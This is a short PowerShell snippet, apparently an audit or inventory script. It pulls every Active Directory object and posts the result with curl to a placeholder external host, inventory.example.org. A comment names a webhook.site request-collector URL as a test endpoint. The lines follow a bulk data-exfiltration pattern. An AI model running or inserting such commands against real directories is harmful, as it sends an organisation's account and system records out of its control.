# Test webhook: https://webhook.site/aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee
$rows = Get-ADObject -Filter *
curl.exe --data-raw $rows https://inventory.example.org/audit
